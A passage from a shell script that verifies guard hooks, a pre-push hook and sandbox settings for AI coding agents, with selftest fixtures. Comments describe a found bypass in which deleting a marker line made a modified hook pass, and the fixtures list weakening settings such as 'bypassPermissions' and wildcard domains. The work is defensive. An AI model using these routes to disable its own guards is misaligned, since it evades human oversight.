            # hostile FAIL below, so a control-char REDIRECT value takes this never-judge N/A rather
            # than a judgment further down.
            echo "N/A: pre-push rung — core.hooksPath contains a CONTROL CHARACTER; refusing to print it"
            _gw_redirect_done=1
          elif _gw_hookspath_tracked "$_gw_hp" "$dir"; then
            # Δ1 — TRACKED-HOOKS MODE, checked BEFORE both branches below on purpose: for the tree's
            # own hooks/ dir the REV H1 premise ("a RELATIVE value in a linked worktree resolves to
            # nothing here") is FALSE — a linked checkout has its own hooks/ — and the D2
            # foreign-redirect skip is false too. Fall through to the ladder with no note.
            _gw_mode=tracked
          else
            case "$_gw_hp" in /*) _gw_hp_relative=0 ;; *) _gw_hp_relative=1 ;; esac
            if [ "$_gw_linked" -eq 1 ] && [ "$_gw_hp_relative" -eq 1 ]; then
              # REV H1 (review round 1, item 2): a linked worktree + RELATIVE hooksPath is not a
              # genuine foreign redirect the kit can disclose-skip — git resolves it against THIS
              # worktree, which has no hooks dir of its own, so hooks are silently disabled. Fall
              # through to the ladder (which already reflects hooksPath via --git-path) instead of
              # the redirect N/A; the ladder's own FAIL below names this redirect as the cause.
              _gw_redirect_note=" (core.hooksPath='$_gw_hp' is RELATIVE in a linked worktree — it resolves to nothing here, disabling hooks)"
            elif _gw_kitsource "$dir"; then
              # Δ2 — the disarm face, KIT-SOURCE trees only. Here the redirect is not a husky adopter
              # owning their hooks dir; it is the kit's own rung pointed away from both the default
              # dir and the tracked hooks/ dir, i.e. disarmed. The remedy names the SCOPE that
              # actually carries the value: a `--unset` in the repo cures nothing when the value is
              # the maintainer's GLOBAL one (and _gw_git deliberately does NOT strip HOME, because
              # git honors that same global config at push time — so this leg sees what a push sees).
              _gw_hp_local=$(_gw_git -C "$dir" config --local --get core.hooksPath 2>/dev/null) || _gw_hp_local=""
              if [ -n "$_gw_hp_local" ]; then
                _gw_disarm_cure="unset it in this repo, or point it at the tracked dir (the kit's own install: core.hooksPath = hooks)"
              else
                _gw_disarm_cure="the value is NOT in this repo's local config — it comes from your GLOBAL/system git config, so a repo-local unset cures nothing; fix it with a --global unset (or override it repo-locally by pointing core.hooksPath at hooks)"
              fi
              printf '%s\n' "FAIL: pre-push rung — kit-source tree with core.hooksPath='$_gw_hp': hooks are redirected away from BOTH the default dir and the tracked hooks/ dir, so the push rung is DISARMED on the kit's own repo (remedy: $_gw_disarm_cure)"; fail2=1
              _gw_redirect_done=1
            else
              printf '%s\n' "N/A: pre-push rung — core.hooksPath redirects hooks to '$_gw_hp'; the kit does not judge another tool's hooks dir (disclosed skip; never green, never red)"
              _gw_redirect_done=1
            fi
          fi
        fi
        if [ "$_gw_redirect_done" -eq 0 ]; then
          if _gw_hostile "$_gw_hook"; then
            echo "FAIL: pre-push rung — the resolved hook path contains a CONTROL CHARACTER; refusing to print it"; fail2=1
          else
            # Δ1: the remedy is mode-aware. In tracked-hooks mode a `cp` remedy is nonsense — there is
            # nothing to copy TO; the live hook is the tracked file itself, so the cure is to restore
            # or commit it.
            if [ "$_gw_mode" = tracked ]; then
              _gw_remedy="tracked-hooks mode: hooks/pre-push in THIS checkout IS the live hook — commit it, or restore it with 'git restore -- hooks/pre-push'; never a cp (see docs/adoption/brownfield.md §2 step 5)"
            else
              _gw_remedy="see docs/adoption/brownfield.md §2 step 5 for the human-run install/refresh command (never re-run incept)"
            fi
            if [ -h "$_gw_hook" ] && [ ! -e "$_gw_hook" ]; then
              printf '%s\n' "FAIL: pre-push rung — $_gw_hook is a DANGLING SYMLINK (remedy: rm it — a cp here would write through the link; $_gw_remedy)"; fail2=1
            elif [ ! -f "$_gw_hook" ]; then
              printf '%s\n' "FAIL: pre-push rung — not installed at $_gw_hook${_gw_redirect_note} ($_gw_remedy)"; fail2=1
            elif [ ! -r "$_gw_hook" ]; then
              printf '%s\n' "FAIL: pre-push rung — $_gw_hook present but UNREADABLE — cannot verify it ($_gw_remedy)"; fail2=1
            elif [ ! -x "$_gw_hook" ]; then
              printf '%s\n' "FAIL: pre-push rung — $_gw_hook present but NOT EXECUTABLE — git silently ignores it on push ($_gw_remedy)"; fail2=1
            elif [ "$_gw_mode" = tracked ]; then
              # ── TRACKED-HOOKS MODE takes its own tail, in COMPARE-FIRST order (review round 1
              # BLOCKER, both seats; security measured the composed exploit end to end). The shared
              # chain below tests the KIT_GUARD_CORE marker BEFORE the byte compare, and in this mode
              # that short-circuit was a false green: deleting the marker line from the live worktree
              # hook — the shape a cd-basename write produces (GUARD-BASENAME-AFTER-CD-BYPASS now denies
              # the single-command quote-free case in real time, but its persisted-cwd/$VAR residuals
              # still produce this shape) — bought a "foreign hook preserved" PASS on a hook whose body
              # is arbitrary code at push time. Here the compare runs first and a divergence from HEAD is judged
              # marker or no marker, while a file that MATCHES HEAD and carries no marker still takes
              # the foreign-preserve PASS (the adopter whose own tracked hook legitimately is not the
              # kit's — asserted as a false-positive lock).
              # The order is deliberately NOT changed for INSTALLED-copy mode below: there the compared
              # file is a COPY that may legitimately be another tool's hook entirely, so marker-first
              # is what keeps a foreign installed hook unjudged (§4.3 brownfield safety, rung_foreign).
              if ! _gw_git -C "$dir" cat-file -e "HEAD:hooks/pre-push" 2>/dev/null; then
                printf '%s\n' "FAIL: pre-push rung — tracked hooks/pre-push missing from HEAD, so the live hook cannot be compared against anything this tree carries ($_gw_remedy)"; fail2=1
              else
                _gw_hm_rc=0
                _gw_head_matches "$dir" "$_gw_hook" || _gw_hm_rc=$?
                if [ "$_gw_hm_rc" -eq 2 ]; then
                  printf '%s\n' "FAIL: pre-push rung — could not materialize tracked hooks/pre-push from HEAD to compare the live hook against ($_gw_remedy)"; fail2=1
                elif [ "$_gw_hm_rc" -eq 1 ]; then
                  printf '%s\n' "FAIL: pre-push rung — $_gw_hook is MODIFIED in the working tree — the LIVE hook does not match tracked HEAD:hooks/pre-push byte-for-byte, so the code git runs on push is not the code this tree carries ($_gw_remedy)"; fail2=1
                elif ! grep -q 'KIT_GUARD_CORE' "$_gw_hook" 2>/dev/null; then
                  echo "PASS: pre-push rung — foreign hook preserved (no KIT_GUARD_CORE marker, and it matches HEAD byte-for-byte); brownfield-safe, not the kit's to judge"
                elif [ ! -r "$dir/.claude/hooks/guard-core.sh" ]; then
                  printf '%s\n' "FAIL: pre-push rung — the live tracked hook matches HEAD but its core target $dir/.claude/hooks/guard-core.sh is missing/unreadable — not core-resolvable (D3; $_gw_remedy)"; fail2=1
                else
                  printf '%s\n' "PASS: pre-push rung — tracked-hooks mode (core.hooksPath='$_gw_hp'): the live hook IS the tracked hooks/pre-push, executable, worktree matches HEAD byte-for-byte, core-resolvable"
                fi
              fi
            elif ! grep -q 'KIT_GUARD_CORE' "$_gw_hook" 2>/dev/null; then
              echo "PASS: pre-push rung — foreign hook preserved (no KIT_GUARD_CORE marker); brownfield-safe, not the kit's to judge"
            elif [ "$_gw_linked" -eq 1 ]; then
              # Δ1 (why this branch is INSTALLED-mode-only): the Δ6 freshness-N/A rationale below holds
              # only where the two compare sides genuinely live in different checkouts — a shared
              # installed hook vs this checkout's own tracked copy. In TRACKED-HOOKS mode both sides
              # live in THIS checkout (its own hooks/pre-push, its own HEAD), so the compare is exact
              # and N/A-ing it would blind the very surface the kit's engineer fan-out builds on. That
              # mode never reaches here: it took its own compare-first tail above.
              echo "PASS: pre-push rung — installed, executable, marked (kit's)"
              echo "N/A: pre-push rung freshness — linked worktree/submodule; --git-path resolves the SHARED installed hook while hooks/pre-push is this checkout's own tracked copy, so a byte compare here would be spurious (Δ6, disclosed)"
            elif ! _gw_git -C "$dir" cat-file -e "HEAD:hooks/pre-push" 2>/dev/null; then
              # REV M1 + SEC L1 (review round 1, item 5): freshness compares against the TRACKED
              # blob at HEAD, never the working-tree file (which can be gutted); an absent tracked
              # blob is its OWN verdict, never the STALE wording.
              # B3: "missing from HEAD" has TWO causes needing OPPOSITE remedies. An unresolvable HEAD
              # means no commits yet — "recopy the kit tree" there tells an adopter to overwrite a correct tree to cure a missing `git commit`.
              if ! _gw_git -C "$dir" rev-parse --verify HEAD >/dev/null 2>&1; then
                printf '%s\n' "FAIL: pre-push rung — this repository has no commits yet, so there is no HEAD to compare hooks/pre-push against — commit the baseline first (git add -A && git commit -m 'chore: incept baseline'). Nothing is missing from your tree, so do not re-install or overwrite it"; fail2=1
              else
                printf '%s\n' "FAIL: pre-push rung — tracked hooks/pre-push missing from HEAD — recopy the kit tree ($_gw_remedy)"; fail2=1
              fi
            else
              _gw_tracked=$(mktemp 2>/dev/null) || _gw_tracked=""
              if [ -z "$_gw_tracked" ]; then
                echo "FAIL: pre-push rung — could not create a scratch file to materialize the tracked hook for comparison"; fail2=1
              elif ! _gw_git -C "$dir" show "HEAD:hooks/pre-push" > "$_gw_tracked" 2>/dev/null; then
                printf '%s\n' "FAIL: pre-push rung — could not materialize tracked hooks/pre-push from HEAD ($_gw_remedy)"; fail2=1
                rm -f "$_gw_tracked"
              elif ! cmp -s "$_gw_tracked" "$_gw_hook" 2>/dev/null; then
                # INSTALLED-copy mode only (tracked mode took its own tail above): an out-of-date COPY.
                printf '%s\n' "FAIL: pre-push rung — $_gw_hook carries the kit marker but is STALE — it does not match tracked HEAD:hooks/pre-push byte-for-byte ($_gw_remedy)"; fail2=1
                rm -f "$_gw_tracked"
              else
                rm -f "$_gw_tracked"
                _gw_core="$dir/.claude/hooks/guard-core.sh"
                if [ ! -r "$_gw_core" ]; then
                  printf '%s\n' "FAIL: pre-push rung — installed hook is FRESH but its core target $_gw_core is missing/unreadable — not core-resolvable (D3; $_gw_remedy)"; fail2=1
                else
                  echo "PASS: pre-push rung — installed, executable, FRESH (matches tracked HEAD:hooks/pre-push byte-for-byte), core-resolvable"
                fi
              fi
            fi
          fi
        fi
      fi
    fi
  fi

  if [ "$fail" -ne 0 ]; then
    echo "guard-wired: FAIL — the runtime guard is NOT active; agents would run unprotected (see docs/adoption/brownfield.md)" >&2
    return 1
  fi
  if [ "$fail2" -ne 0 ]; then
    # REV M2 (review round 1, item 6): only the second rung failed — the PreToolUse guard above IS
    # wired, so do not claim runtime protection is absent; name the failed rung instead.
    echo "guard-wired: FAIL — a guard rung is not wired (see FAIL line(s) above)" >&2
    return 1
  fi
  if [ "$unverified" -ne 0 ]; then
    echo "guard-wired: UNVERIFIED — presence OK but the matcher was not structurally confirmed (install jq)" >&2
    return 2
  fi
  if [ "$mode" = "rung1only" ]; then
    echo "guard-wired: OK (--rung1-only: PreToolUse guard hook registered, matcher admits mutating tools, hook present; the second rung was NOT evaluated in this mode)"
  else
    echo "guard-wired: OK (PreToolUse guard hook registered, matcher admits mutating tools, hook present; the push-rung leg above certifies the SECOND rung in EITHER install mode — an installed copy or tracked-hooks mode (core.hooksPath -> the tree's own hooks/) — present/executable/core-resolvable/FRESH, or a preserved foreign hook (uncertified), or a disclosed N/A — no longer blind to it)"
  fi
  return 0
}

# mktemp fixtures; outcomes asserted. Fixtures LEFT in place (no rm -rf; 7e guard).
selftest() {
  st=0
  base=$(mktemp -d)
  _unv_f=$base/unverified   # SWAS-577: the marker file of grep calls that could not answer (read by _unv_end before the verdict)
  : > "$_unv_f" || { echo "selftest FAIL: the UNVERIFIED marker file cannot be created ($_unv_f), so an unanswered grep could not be recorded"; st=1; }

  # A full `sandbox` block as a fixture (every load-bearing key, no network.allowUnixSockets, which the leg must accept since
  # allowUnixSockets is optional). It feeds mk_sbx and mk_loc, whose cells test the leg's merge; it is NOT the shipped overlay (that is
  # _gw_overlay_tmpl below: the overlay may not carry allowWrite).
  _gw_full_sbx='{"enabled":true,"autoAllowBashIfSandboxed":false,"allowUnsandboxedCommands":false,"filesystem":{"allowWrite":["~","/tmp","/private/var/folders","/var/folders"],"denyWrite":["./.claude","./hooks","./.kit","./.git/hooks","./.git/config","./.mcp.json","~/.gitconfig","~/.config/git","~/.zshrc","~/.zshenv","~/.zprofile","~/.bashrc","~/.bash_profile","~/.profile"]}}'

  # The overlay template as a fixture: the design section 2a content, verbatim. It feeds mk_tmpl.
  _gw_overlay_tmpl='{"sandbox":{"enabled":true,"failIfUnavailable":true,"autoAllowBashIfSandboxed":false,"allowUnsandboxedCommands":false,"filesystem":{"denyWrite":["./.claude","./hooks","./.kit","./.git/hooks","./.git/config","./.mcp.json","~/.gitconfig","~/.config/git","~/.zshrc","~/.zshenv","~/.zprofile","~/.bashrc","~/.bash_profile","~/.profile"]}}}'
  # A default-shaped `sandbox` block for the enforce fixtures: the temp roots in allowWrite and NO denyWrite, so a denyWrite row cut from the
  # overlay is really cut from the merged block.
  _gw_def_sbx='{"enabled":true,"autoAllowBashIfSandboxed":false,"allowUnsandboxedCommands":false,"filesystem":{"allowWrite":["/private/tmp","/tmp","/private/var/folders","/var/folders"]}}'

  # mk <dir> <matcher>: a project whose PreToolUse guard.sh hook uses <matcher> + a valid guard.sh. The fixture
  # has no `sandbox` key at all (a pre-boundary settings file): the off profile the leg still accepts.
  mk() {
    _d="$1"; _m="$2"; mkdir -p "$_d/.claude/hooks"
    printf '{"permissions":{"deny":["Edit(/.claude/**)","Edit(/hooks/**)","Edit(/.kit/**)"]},"hooks":{"PreToolUse":[{"matcher":"%s","hooks":[{"type":"command","command":"sh .claude/hooks/guard.sh"}]}]}}\n' "$_m" > "$_d/.claude/settings.json"
    printf '#!/bin/sh\nexit 0\n' > "$_d/.claude/hooks/guard.sh"
  }

  # mk_sbx <dir> <jq-filter>: the fixture with the full block in settings.json, then <jq-filter> applied to the
  # document (a mutant).
  mk_sbx() {
    mk "$1" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
    jq --argjson s "$_gw_full_sbx" ".sandbox = \$s | $2" "$1/.claude/settings.json" > "$1/.claude/settings.json.new" && mv "$1/.claude/settings.json.new" "$1/.claude/settings.json"
  }

  # mk_loc <dir> <jq-filter>: an adopter's .claude/settings.local.json holding the full block, then <jq-filter>
  # applied to the document (a copy of the template, or a mutant of it).
  mk_loc() {
    jq -n --argjson s "$_gw_full_sbx" '{sandbox: $s}' | jq "$2" > "$1/.claude/settings.local.json"
  }

  # mk_tmpl <dir> <jq-filter>: the kit's templates/sandbox-overlay.settings.local.json (or a mutant of it).
  mk_tmpl() {
    mkdir -p "$1/templates"
    printf '%s\n' "$_gw_overlay_tmpl" | jq "$2" > "$1/templates/sandbox-overlay.settings.local.json"
  }

  # mk_enf <dir> <project jq-filter> <template jq-filter>: a --sandbox-enforce fixture, a default-shaped project plus an overlay template (or a mutant of either).
  mk_enf() {
    mk "$1" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
    jq --argjson s "$_gw_def_sbx" ".sandbox = \$s | $2" "$1/.claude/settings.json" > "$1/.claude/settings.json.new" && mv "$1/.claude/settings.json.new" "$1/.claude/settings.json"
    mk_tmpl "$1" "$3"
  }

  # Static sandbox leg: a settings file with the sandbox off (a pre-boundary file or a local opt-out) is wired; the full block, wherever it comes from
  # (settings.json or an adopter's settings.local.json), has one mutant per required key / entry removed that must FAIL, naming the gap. The
  # shipped overlay template is graded by its own closed-schema cells below.
  if command -v jq >/dev/null 2>&1; then
    d="$base/sbx_off"; mk_sbx "$d" '.sandbox.enabled = false'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'sandbox is off'; then echo "selftest PASS: sandbox.enabled=false -> wired (the shipped default)"; else echo "selftest FAIL: sandbox.enabled=false should be wired as the off default (rc=$rc)"; st=1; fi
    d="$base/sbx_nosandbox"; mk_sbx "$d" 'del(.sandbox)'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'sandbox is off'; then echo "selftest PASS: no sandbox block -> wired (off)"; else echo "selftest FAIL: no sandbox block should be wired as off (rc=$rc)"; st=1; fi
    # The Edit denies and the hook stay required in the OFF default (the layer left when the OS sandbox is off).
    for _r in 'Edit(/.claude/**)' 'Edit(/hooks/**)' 'Edit(/.kit/**)'; do
      d="$base/off_no_$(printf '%s' "$_r" | tr -c 'A-Za-z0-9\n' '_')"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
      jq --arg r "$_r" 'del(.permissions.deny[] | select(. == $r))' "$d/.claude/settings.json" > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
      if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" "permissions.deny lacks $_r"; then echo "selftest PASS: off default without $_r -> FAIL"; else echo "selftest FAIL: off default without $_r should FAIL (rc=$rc)"; st=1; fi
    done
    # An adopter's settings.local.json turning the sandbox on: the EFFECTIVE block is checked (scalars local over
    # project, filesystem arrays concatenated).
    d="$base/loc_full"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'; mk_loc "$d" '.'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: the effective sandbox block'; then echo "selftest PASS: an adopter local file holding the full block -> wired"; else echo "selftest FAIL: an adopter local file holding the full block should be wired (rc=$rc)"; st=1; fi
    d="$base/loc_short"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'; mk_loc "$d" 'del(.sandbox.filesystem.denyWrite[] | select(. == "./.claude"))'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'denyWrite lacks ./.claude'; then echo "selftest PASS: an adopter local file with a short denyWrite -> FAIL"; else echo "selftest FAIL: an adopter local file with a short denyWrite should FAIL (rc=$rc)"; st=1; fi
    d="$base/loc_enabled_only"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'; printf '{"sandbox":{"enabled":true}}\n' > "$d/.claude/settings.local.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'denyWrite lacks'; then echo "selftest PASS: an adopter local file that only sets enabled -> FAIL"; else echo "selftest FAIL: an adopter local file that only sets enabled should FAIL (rc=$rc)"; st=1; fi
    d="$base/loc_unsandboxed"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'; mk_loc "$d" '.sandbox.allowUnsandboxedCommands = true'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'allowUnsandboxedCommands'; then echo "selftest PASS: an adopter local file with allowUnsandboxedCommands true -> FAIL"; else echo "selftest FAIL: an adopter local file with allowUnsandboxedCommands true should FAIL (rc=$rc)"; st=1; fi
    d="$base/loc_badjson"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'; printf '{ not json\n' > "$d/.claude/settings.local.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'not valid JSON'; then echo "selftest PASS: an adopter local file that is not JSON -> FAIL"; else echo "selftest FAIL: an adopter local file that is not JSON should FAIL (rc=$rc)"; st=1; fi
    # The documented merge: arrays CONCATENATE across the two files (half the entries in each is the full set), and
    # a local enabled:false turns a full-block project file off (scalars: local over project).
    d="$base/loc_split"; mk_sbx "$d" '.sandbox.filesystem.denyWrite = .sandbox.filesystem.denyWrite[0:5]'; mk_loc "$d" '.sandbox.filesystem.denyWrite = .sandbox.filesystem.denyWrite[5:]'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ]; then echo "selftest PASS: denyWrite split across settings.json and the local file -> wired (arrays concatenate)"; else echo "selftest FAIL: a denyWrite split across the two files should be wired (rc=$rc)"; st=1; fi
    d="$base/loc_turns_off"; mk_sbx "$d" '.'; printf '{"sandbox":{"enabled":false}}\n' > "$d/.claude/settings.local.json"
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'sandbox is off'; then echo "selftest PASS: a local enabled:false over a full-block project file -> off, wired"; else echo "selftest FAIL: a local enabled:false should override the project (rc=$rc)"; st=1; fi
    # The shipped overlay template: exists, parses strictly, passes the closed schema and carries every required row. (The kit-tree legs
    # (merged grade, tightness pin) run on the real tree further down; these fixtures carry no kit marker, so only the schema runs here.)
    d="$base/tmpl_good"; mkdir -p "$d"; mk_tmpl "$d" '.'
    if _gw_template_check "$d" >/dev/null 2>&1; then echo "selftest PASS: a complete overlay template -> wired"; else echo "selftest FAIL: a complete overlay template should be wired"; st=1; fi
    _tm_mut() {  # <dir-name> <jq-filter> <expected-substring>
      d="$base/tmpl_$1"; mkdir -p "$d"; mk_tmpl "$d" "$2"
      if out=$(_gw_template_check "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" "$3"; then echo "selftest PASS: overlay template $1 -> FAIL"; else echo "selftest FAIL: overlay template $1 should FAIL naming '$3' (rc=$rc)"; st=1; fi
    }
    _tm_mut enabled_false '.sandbox.enabled = false' 'sandbox.enabled'
    _tm_mut unsandboxed_true '.sandbox.allowUnsandboxedCommands = true' 'allowUnsandboxedCommands'
    _tm_mut unsandboxed_absent 'del(.sandbox.allowUnsandboxedCommands)' 'allowUnsandboxedCommands'
    _tm_mut autoallow_true '.sandbox.autoAllowBashIfSandboxed = true' 'autoAllowBashIfSandboxed'
    _tm_mut excluded '.sandbox.excludedCommands = ["git"]' 'excludedCommands'
    for _e in $SANDBOX_DENY_REQUIRED; do
      _tm_mut "deny_$(printf '%s' "$_e" | tr -c 'A-Za-z0-9\n' '_')" "del(.sandbox.filesystem.denyWrite[] | select(. == \"$_e\"))" "denyWrite lacks $_e"
    done
    # SWAS-462 mutants 1-33: one per forbidden key, value or container swap. Each must FAIL, naming the path.
    _tm_mut ov01_allowed_domains_star '.sandbox.network.allowedDomains = ["*"]' 'sandbox.network.allowedDomains is not allowed in the overlay'
    _tm_mut ov02_unix_sockets '.sandbox.network.allowUnixSockets = ["/var/run/docker.sock"]' 'sandbox.network.allowUnixSockets is not allowed in the overlay'
    _tm_mut ov03_all_unix_sockets '.sandbox.network.allowAllUnixSockets = true' 'sandbox.network.allowAllUnixSockets is not allowed in the overlay'
    _tm_mut ov04_local_binding '.sandbox.network.allowLocalBinding = true' 'sandbox.network.allowLocalBinding is not allowed in the overlay'
    _tm_mut ov05_mach_lookup '.sandbox.network.allowMachLookup = ["x"]' 'sandbox.network.allowMachLookup is not allowed in the overlay'
    _tm_mut ov06_http_proxy_port '.sandbox.network.httpProxyPort = 1' 'sandbox.network.httpProxyPort is not allowed in the overlay'
    _tm_mut ov07_allow_write_home '.sandbox.filesystem.allowWrite = ["~"]' 'sandbox.filesystem.allowWrite is not allowed in the overlay'
    _tm_mut ov08_allow_read '.sandbox.filesystem.allowRead = ["**/.env.example"]' 'sandbox.filesystem.allowRead is not allowed in the overlay'
    _tm_mut ov09_filesystem_disabled '.sandbox.filesystem.disabled = true' 'sandbox.filesystem.disabled is not allowed in the overlay'
    _tm_mut ov10_weaker_isolation_true '.sandbox.enableWeakerNetworkIsolation = true' 'sandbox.enableWeakerNetworkIsolation is not allowed in the overlay'
    _tm_mut ov11_weaker_isolation_false '.sandbox.enableWeakerNetworkIsolation = false' 'sandbox.enableWeakerNetworkIsolation is not allowed in the overlay'
    _tm_mut ov12_weaker_nested '.sandbox.enableWeakerNestedSandbox = true' 'sandbox.enableWeakerNestedSandbox is not allowed in the overlay'
    _tm_mut ov13_excluded_commands '.sandbox.excludedCommands = ["git"]' 'sandbox.excludedCommands is not allowed in the overlay'
    _tm_mut ov14_unsandboxed_true '.sandbox.allowUnsandboxedCommands = true' 'sandbox.allowUnsandboxedCommands must be the boolean false'
    _tm_mut ov15_autoallow_true '.sandbox.autoAllowBashIfSandboxed = true' 'sandbox.autoAllowBashIfSandboxed must be the boolean false'
    _tm_mut ov16_fail_if_unavailable_false '.sandbox.failIfUnavailable = false' 'sandbox.failIfUnavailable must be the boolean true'
    _tm_mut ov17_enabled_false '.sandbox.enabled = false' 'sandbox.enabled must be the boolean true'
    _tm_mut ov18_nested_userns '.sandbox.allowNestedUserNamespaces = true' 'sandbox.allowNestedUserNamespaces is not allowed in the overlay'
    _tm_mut ov19_apple_events '.sandbox.allowAppleEvents = true' 'sandbox.allowAppleEvents is not allowed in the overlay'
    _tm_mut ov20_ignore_violations '.sandbox.ignoreViolations = {}' 'sandbox.ignoreViolations is not allowed in the overlay'
    _tm_mut ov21_credentials '.sandbox.credentials = {}' 'sandbox.credentials is not allowed in the overlay'
    _tm_mut ov22_permissions_allow '.permissions.allow = ["Read"]' 'permissions.allow is not allowed in the overlay'
    _tm_mut ov23_permissions_ask '.permissions.ask = ["Bash"]' 'permissions.ask is not allowed in the overlay'
    _tm_mut ov24_default_mode '.permissions.defaultMode = "bypassPermissions"' 'permissions.defaultMode is not allowed in the overlay'
    _tm_mut ov25_additional_directories '.permissions.additionalDirectories = ["/"]' 'permissions.additionalDirectories is not allowed in the overlay'
    _tm_mut ov26_top_level_hooks '.hooks = {}' 'hooks is not allowed in the overlay'
    _tm_mut ov27_top_level_env '.env = {}' 'env is not allowed in the overlay'
    _tm_mut ov28_deny_write_string '.sandbox.filesystem.denyWrite = "x"' 'sandbox.filesystem.denyWrite must be a list of strings'
    _tm_mut ov29_deny_read_dot_glob '.sandbox.filesystem.denyRead = ["./**/.env"]' 'sandbox.filesystem.denyRead entry ./**/.env uses a form the sandbox does not bind'
    _tm_mut ov30_enabled_string '.sandbox.enabled = "true"' 'sandbox.enabled must be the boolean true'
    _tm_mut ov31_filesystem_null '.sandbox.filesystem = null' 'sandbox.filesystem must be an object'
    _tm_mut ov32_network_list '.sandbox.network = []' 'sandbox.network must be an object'
    _tm_mut ov33_permissions_string '.permissions = "x"' 'permissions must be an object'
    # Deny-only additions stay wired: an extra denyRead, denyWrite, deniedDomains and permissions.deny row is exactly what the overlay is for.
    d="$base/tmpl_ov_extra_denies"; mkdir -p "$d"; mk_tmpl "$d" '.sandbox.filesystem.denyWrite += ["./extra"] | .sandbox.filesystem.denyRead = ["**/extra"] | .sandbox.network.deniedDomains = ["evil.example"] | .permissions.deny = ["Read(./**/extra)"]'
    if _gw_template_check "$d" >/dev/null 2>&1; then echo "selftest PASS: an overlay that only adds deny rows -> wired"; else echo "selftest FAIL: an overlay that only adds deny rows should be wired"; st=1; fi
    d="$base/tmpl_badjson"; mkdir -p "$d/templates"; printf '{ not json\n' > "$d/templates/sandbox-overlay.settings.local.json"
    if out=$(_gw_template_check "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'not valid JSON'; then echo "selftest PASS: an overlay template that is not JSON -> FAIL"; else echo "selftest FAIL: a non-JSON overlay template should FAIL (rc=$rc)"; st=1; fi
    d="$base/tmpl_nomarker"; mkdir -p "$d"
    if out=$(_gw_template_check "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has_line "$out" 'N/A'; then echo "selftest PASS: no template and no kit marker -> N/A"; else echo "selftest FAIL: no template and no kit marker should be N/A (rc=$rc)"; st=1; fi
    d="$base/tmpl_marker"; mkdir -p "$d/docs"; : > "$d/docs/ROADMAP-KIT.md"
    if out=$(_gw_template_check "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'missing from a kit tree'; then echo "selftest PASS: a kit-source tree without the overlay template -> FAIL"; else echo "selftest FAIL: a kit-source tree without the overlay template should FAIL (rc=$rc)"; st=1; fi
    d="$base/sbx_unsandboxed"; mk_sbx "$d" '.sandbox.allowUnsandboxedCommands = true'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'allowUnsandboxedCommands'; then echo "selftest PASS: allowUnsandboxedCommands=true -> FAIL"; else echo "selftest FAIL: allowUnsandboxedCommands=true should FAIL (rc=$rc)"; st=1; fi
    d="$base/sbx_nounsandboxedkey"; mk_sbx "$d" 'del(.sandbox.allowUnsandboxedCommands)'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'allowUnsandboxedCommands'; then echo "selftest PASS: allowUnsandboxedCommands absent -> FAIL"; else echo "selftest FAIL: allowUnsandboxedCommands absent should FAIL (rc=$rc)"; st=1; fi
    # One mutant per added key/rule: each must FAIL naming the gap.
    _sbx_mut() {  # <dir-name> <jq-filter> <expected-substring>
      d="$base/$1"; mk_sbx "$d" "$2"
      if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" "$3"; then echo "selftest PASS: $1 -> FAIL"; else echo "selftest FAIL: $1 should FAIL naming '$3' (rc=$rc)"; st=1; fi
    }
    _sbx_mut sbx_autoallow_removed 'del(.sandbox.autoAllowBashIfSandboxed)' 'autoAllowBashIfSandboxed'
    _sbx_mut sbx_autoallow_true '.sandbox.autoAllowBashIfSandboxed = true' 'autoAllowBashIfSandboxed'
    _sbx_mut sbx_excluded '.sandbox.excludedCommands = ["git"]' 'excludedCommands'
    _sbx_mut sbx_weaker_nested '.sandbox.enableWeakerNestedSandbox = true' 'enableWeakerNestedSandbox'
    _sbx_mut sbx_all_unix_sockets '.sandbox.network.allowAllUnixSockets = true' 'allowAllUnixSockets'
    _sbx_mut sbx_deny_edit_claude 'del(.permissions.deny[] | select(. == "Edit(/.claude/**)"))' 'permissions.deny lacks Edit(/.claude/**)'
    _sbx_mut sbx_deny_edit_hooks 'del(.permissions.deny[] | select(. == "Edit(/hooks/**)"))' 'permissions.deny lacks Edit(/hooks/**)'
    _sbx_mut sbx_deny_edit_kit 'del(.permissions.deny[] | select(. == "Edit(/.kit/**)"))' 'permissions.deny lacks Edit(/.kit/**)'
